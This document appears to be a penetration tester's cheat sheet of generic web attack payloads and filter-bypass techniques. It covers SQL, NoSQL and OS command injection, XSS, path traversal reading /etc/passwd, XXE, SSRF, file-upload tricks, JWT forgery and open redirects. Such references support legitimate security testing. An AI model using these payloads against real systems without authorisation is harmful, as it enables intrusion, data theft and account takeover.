# Payload and filter-bypass notebook

Generic payloads and techniques for web testing, grouped by class. Not specific to
any application. Start with the plain payload; when it is blocked or altered,
work out what the filter does (compare what you sent with what came back), then
pick a bypass that defeats that specific behaviour. Change one thing at a time.

## How to read a filter

1. Send a harmless marker (e.g. `zzq123`) and find where and how it is reflected
   or used.
2. Add one special character at a time (`'` `"` `<` `>` `;` `|` `/` `.`) and note
   which are removed, encoded, escaped or cause an error.
3. Common filter behaviours, and what usually defeats them:
   - **Removes a string once** (e.g. deletes `../` or `<script>` a single time):
     nest it so removal reassembles it, `....//` -> `../`,
     `<scr<script>ipt>` -> `<script>`, `hthttp://tp://` -> `http://`.
   - **Case-sensitive match**: change case, `<ScRiPt>`, `SeLeCt`.
   - **Blocklist of characters or words**: use an equivalent that is not on the
     list (see each class below).
   - **Escapes quotes**: look for a context that needs no quotes (numeric SQL
     parameters, JavaScript contexts, attribute values without quotes).
   - **Checks the start or end of a value**: put the allowed value where the
     check looks and the payload elsewhere (`allowed.example@evil`,
     `file.jpg.php`, `allowed/../../target`).
   - **Decodes once, checks, then decodes again**: double-encode (`%252e%252e%252f`).
   - **Client-side only**: send the request directly, bypassing the browser.

## SQL injection

- Detection: `'` `"` `\` `')` `"))`; `1 AND 1=1` / `1 AND 1=2`;
  `' AND '1'='1` / `' AND '1'='2`; `1' ORDER BY 1-- -` (increase until error).
- Comments: `-- -` (note the trailing space/char), `#`, `/* */`.
- UNION: `' UNION SELECT NULL,NULL-- -` (match the column count), then put
  `@@version`, `version()`, `user()`, `database()` in a displayed column.
- Listing tables/columns: `information_schema.tables`,
  `information_schema.columns` (MySQL/PostgreSQL/MSSQL); `sqlite_master`
  (SQLite); `all_tables` (Oracle).
- Concatenating several values into one column: `CONCAT(a,0x3a,b)`,
  `GROUP_CONCAT(...)` (MySQL), `a||':'||b` (SQLite/PostgreSQL/Oracle).
- Numeric parameter (no quotes needed): `1 OR 1=1`, `1 UNION SELECT ...`.
- Quotes escaped: use numeric contexts; hex strings `0x61646d696e` for 'admin';
  `CHAR(97,100,109,105,110)`.
- Spaces filtered: `/**/`, `%09`, `%0a`, parentheses `UNION(SELECT(1),(2))`.
- Keywords filtered: case changes, inline comments `UN/**/ION`, nesting if
  removed once.
- Time-based: `AND SLEEP(5)` (MySQL), `;SELECT pg_sleep(5)` (PostgreSQL),
  `;WAITFOR DELAY '0:0:5'` (MSSQL), `AND 1=randomblob(500000000)` (SQLite,
  heavy; use sparingly).
- Login bypass: `' OR '1'='1'-- -`, `admin'-- -`, `' OR 1=1 LIMIT 1-- -`.
- Values sent from a dropdown or hidden field are still user input: intercept
  and change them.

## NoSQL injection

- Query string: `user[$ne]=x&pass[$ne]=x`, `id[$gt]=`, `name[$regex]=^a`.
- JSON body: `{"user": {"$ne": null}, "pass": {"$ne": null}}`,
  `{"id": {"$in": [1,2,3]}}`.
- Server-side JavaScript: `' || '1'=='1`, `';sleep(5000);'`,
  `1; return true`.
- Update endpoints: replace an id with an operator to see if more records change.

## OS command injection

- Separators: `;id`, `|id`, `||id`, `&id`, `&&id`, `%0aid` (newline),
  `` `id` ``, `$(id)`.
- If `;` and `&&` are blocked, try `|`, `||`, `&`, newline, backticks, `$()`.
- If spaces are blocked: `${IFS}` (`cat${IFS}/etc/passwd`), `<` redirection
  (`cat</etc/passwd`), `%09`.
- If command names are blocked: quotes inside the word (`w'h'o'am'i`,
  `w"h"oami`), backslashes (`wh\oami`), variables.
- Blind: `;sleep 5`, `|sleep 5`; or write output to a web-served location and
  fetch it.

## Cross-site scripting

- Basic: `<script>alert(1)</script>`.
- When `<script>` is removed or blocked: event handlers on other tags,
  `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`,
  `<body onload=alert(1)>`, `<details open ontoggle=alert(1)>`,
  `<iframe src="javascript:alert(1)">`.
- Case and nesting: `<ScRiPt>alert(1)</sCrIpT>`,
  `<scr<script>ipt>alert(1)</script>`.
- Attribute context: `" onmouseover="alert(1)`, `"><svg onload=alert(1)>`,
  `' autofocus onfocus='alert(1)`.
- JavaScript string context: `';alert(1);//`, `</script><script>alert(1)</script>`.
- URL context: `javascript:alert(1)`.
- Parentheses blocked: `` alert`1` ``, `onerror=alert;throw 1`.
- Length-limited fields: the shortest working handler payload; check whether the
  limit is client-side only (send the request directly).
- DOM: payloads in the URL fragment (`#<img src=x onerror=alert(1)>`) or query,
  where client code writes them into the page.
- Content-Security-Policy: read the policy; look for allowed script sources you
  can supply content to, `unsafe-inline`, `unsafe-eval`, or JSONP-style
  endpoints on allowed hosts.

## Path traversal and file inclusion

- `../../../../etc/passwd`, `..\..\..\windows\win.ini`.
- Absolute path: `/etc/passwd`.
- Removed once: `....//....//etc/passwd`, `..././..././etc/passwd`.
- Encoded: `%2e%2e%2f`, `%2e%2e/`, `..%2f`, double `%252e%252e%252f`,
  UTF-8 overlong `%c0%ae%c0%ae/`.
- Required prefix: `allowed/../../../etc/passwd`.
- Required extension: null byte `%00` (old platforms), or a path ending that
  satisfies the check; if the server decodes twice, double-encode the null byte.
- PHP wrappers (if the platform is PHP):
  `php://filter/convert.base64-encode/resource=index.php` (read source),
  `data://text/plain;base64,<base64 of PHP code>` (run code, if allowed),
  `file:///etc/passwd`.
- Remote inclusion (if enabled): an `http://` URL; if `http://` is stripped once,
  nest it (`hthttp://tp://`) or change case (`HTTP://`).

## File upload

- Extension checks: alternative executable extensions (`.php5`, `.phtml`,
  `.phar`, `.php.jpg` where misconfigured), case (`.PhP`), trailing characters
  (`.php.`, `.php%20`), double extensions.
- MIME check (Content-Type header of the uploaded part): set it to an allowed
  type such as `image/jpeg` or `image/png` while keeping your content.
- Magic-byte check: start the file with a real image header (e.g. `GIF89a;`)
  followed by your content.
- Client-side checks: send the multipart request directly.
- Active content that does not need server execution: SVG or HTML with script,
  served from the same origin (stored XSS).
- After upload, find the stored path (response, page source, predictable
  directory) and request it.

## Server-side request forgery

- Loopback: `http://127.0.0.1/`, `http://localhost/`, `http://[::1]/`,
  `http://127.1/`, `http://0/`, `http://2130706433/` (decimal), `http://0x7f000001/`.
- Other ports on loopback to reach internal services.
- Scheme changes where supported: `file:///etc/passwd`, `gopher://`, `dict://`.
- Allow-list bypasses: `http://allowed.example@127.0.0.1/`,
  `http://127.0.0.1#allowed.example`, open redirects on an allowed host.
- Evidence: fetch whatever the server stored or returned and quote it.

## XML external entities

```
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
```
- Try wherever XML is parsed: XML bodies (also by switching Content-Type of a
  JSON endpoint to `application/xml`), file uploads (XML, SVG, office documents).
- Parameter entities and error-based or out-of-band techniques when the entity
  is not reflected.

## Server-side template injection

- Probe: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `{{7*'7'}}` (49 vs 7777777
  distinguishes engines).

## Authentication, sessions and tokens

- JWT: decode header and payload; try `"alg":"none"` with an empty signature;
  change claims (role, user id, email) and re-sign with a guessed weak secret
  (`secret`, `password`, the app name, an empty string); check whether a token
  with an invalid signature is accepted; check whether signing keys or secrets
  are exposed anywhere the application serves files or in client code; test
  algorithm confusion (an RS256 public key used as an HS256 secret).
- Session ids: request many and compare (increments, timestamps, short length).
- Weak password hashes: unsalted MD5/SHA-1 values can often be identified by
  length (32/40 hex characters) and looked up offline in wordlists.
- Mass assignment: add `role`, `isAdmin`, `admin`, `userType` fields to
  registration or profile updates.

## Open redirect

- `?next=https://evil.example`, `//evil.example`, `/\evil.example`,
  `https:evil.example`, `https://allowed.example.evil.example`,
  `https://evil.example/?x=allowed.example`, `https://evil.example#allowed.example`.

## CSRF

- Remove the token; send an empty token; reuse a token from another session;
  change POST to GET; change the Content-Type to a simple form type.
- Build a minimal HTML form that auto-submits the request to show it works
  cross-site.
